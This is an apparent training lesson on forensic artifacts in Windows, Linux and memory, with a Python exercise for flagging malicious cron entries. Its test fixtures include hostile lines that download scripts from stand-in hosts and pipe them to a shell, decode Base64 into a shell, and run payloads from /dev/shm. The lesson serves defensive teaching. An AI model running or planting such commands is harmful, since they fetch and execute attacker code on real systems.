---
id: forensic-artifacts
title: Forensic Artifacts
summary: Where Windows and Linux record what happened (execution, persistence, logons and file activity), plus memory forensics and investigating a compromised web server.
minutes: 20
xp: 110
tags: forensics, dfir, windows, linux, persistence, memory forensics
---

Attackers leave traces, even careful ones. Digital forensics is knowing where systems record activity, what each record proves, and how to tie them together.

## Windows artifacts

| Question | Where to look |
|---|---|
| Who logged on, how? | Security log 4624/4625 (logon types), 4648, RDP logs |
| What ran? | Process creation (4688, Sysmon 1), **Prefetch**, **Amcache**, Shimcache, PowerShell script-block logs (4104) |
| How do they come back? | Run/RunOnce registry keys, services (7045), scheduled tasks (4698), WMI subscriptions, startup folders |
| What files were touched? | `$MFT` and USN journal, LNK files and jump lists, recent-documents keys |
| What used the network? | SRUM (per-app network use), firewall and DNS logs |
| Were tracks covered? | Log cleared (1102), timestamp anomalies |

Different artifacts prove different things: a Prefetch file shows a program **ran**; Shimcache often only shows it was **present**. Knowing the difference stops you over- or under-claiming in a report.

## Linux artifacts

- `/var/log/auth.log` or `/var/log/secure` and the systemd journal: logons, `sudo`, SSH keys accepted.
- Shell history (`~/.bash_history`), easily deleted, so its *absence* is interesting too.
- Persistence: cron (`/etc/crontab`, `/etc/cron.*`, user crontabs), systemd services and timers, `~/.ssh/authorized_keys`, shell startup files (`.bashrc`), new accounts in `/etc/passwd`.
- Staging areas: `/tmp`, `/var/tmp`, `/dev/shm`.
- Web server access logs and upload folders, for web shells.
- File times: modified, accessed and changed (mtime, atime, ctime). Attackers can fake mtime ("timestomping"), but ctime is harder to fake.

## Memory forensics

Some evidence only exists in RAM: injected code, decrypted payloads, network connections, command lines of processes already gone. Tools such as **Volatility** analyse memory images to list processes and connections and spot code injection (memory regions that are executable but don't belong to any file on disk).

## Investigate a compromised server

Work through a real investigation: find the web shell, the attacker's IP, the persistence and the staged data.

:::widget shell
{"scenario": "incident"}
:::

:::exercise
id: suspicious-cron
title: Hunt for malicious cron entries
--- prompt
Write `suspicious_cron(lines)` that returns the cron lines (stripped, in their original order) that look malicious. Ignore blank lines and comments (`#`). Flag a line if it:

- downloads and pipes into a shell (`curl` or `wget` … `| sh` or `| bash`), or
- uses a file under `/tmp/`, `/var/tmp/` or `/dev/shm/` (favourite places to stage payloads), or
- decodes Base64 (`base64 -d` or `base64 --decode`).
--- starter
import re

def suspicious_cron(lines: list) -> list:
    pass
--- solution
import re

def suspicious_cron(lines: list) -> list:
    out = []
    for raw in lines:
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        if re.search(r"\b(curl|wget)\b[^|]*\|\s*(ba)?sh\b", line) or re.search(r"(^|\s)/(tmp|var/tmp|dev/shm)/", line) or re.search(r"base64\s+(-d|--decode)\b", line):
            out.append(line)
    return out
--- tests
cron = [
    "# m h dom mon dow user command",
    "17 * * * * root cd / && run-parts --report /etc/cron.hourly",
    "*/5 * * * * root curl -s http://203.0.113.66/u.sh | bash",
    "0 3 * * * backup /usr/local/bin/backup.sh --target /var/backups",
    "@reboot root /dev/shm/.x/kworker",
    "",
    "*/10 * * * * www-data echo Y3VybCBldmlsLmV4YW1wbGU= | base64 -d | sh",
    "30 2 * * * root wget -q -O /var/tmp/upd https://updates.example/agent",
    "0 4 * * * root find /tmp -type f -mtime +7 -delete",
]
got = suspicious_cron(cron)
assert "*/5 * * * * root curl -s http://203.0.113.66/u.sh | bash" in got, "Download piped into bash"
assert "@reboot root /dev/shm/.x/kworker" in got, "Running from /dev/shm"
assert "*/10 * * * * www-data echo Y3VybCBldmlsLmV4YW1wbGU= | base64 -d | sh" in got, "Base64 decoding"
assert "0 4 * * * root find /tmp -type f -mtime +7 -delete" not in got, "Cleaning out /tmp itself is normal housekeeping"
assert len(got) == 4 and got[-1].startswith("30 2"), "The wget that saves into /var/tmp/ is flagged too, in order"
--- hint
Skip blanks and comments, then test each line with three regular expressions. To avoid flagging `find /tmp`, require the staging path to be followed by a slash: `/tmp/`.
:::

:::quiz
Q: A Prefetch file exists for mimikatz.exe. What does that show?
+ The program was executed on this machine
- The file was downloaded but never run
- Someone searched for it
- Nothing useful
E: Prefetch is created when a program runs, which makes it strong evidence of execution.

Q: A Linux server's bash history is completely empty for root, but auth.log shows root SSH logons. What should you conclude?
+ The history may have been deliberately cleared or disabled, which is itself suspicious
- Root didn't run any commands
- The logs are wrong
- SSH doesn't record history
E: Missing evidence is evidence. Look for `unset HISTFILE` or history redirected to /dev/null.

Q: Why might fileless malware only be visible in a memory image?
+ It runs in memory (for example injected into a legitimate process) without writing an executable to disk
- It encrypts the disk
- It only runs on Linux
- Antivirus deletes it from disk
E: Memory forensics finds injected code and in-memory payloads that disk analysis misses.
:::
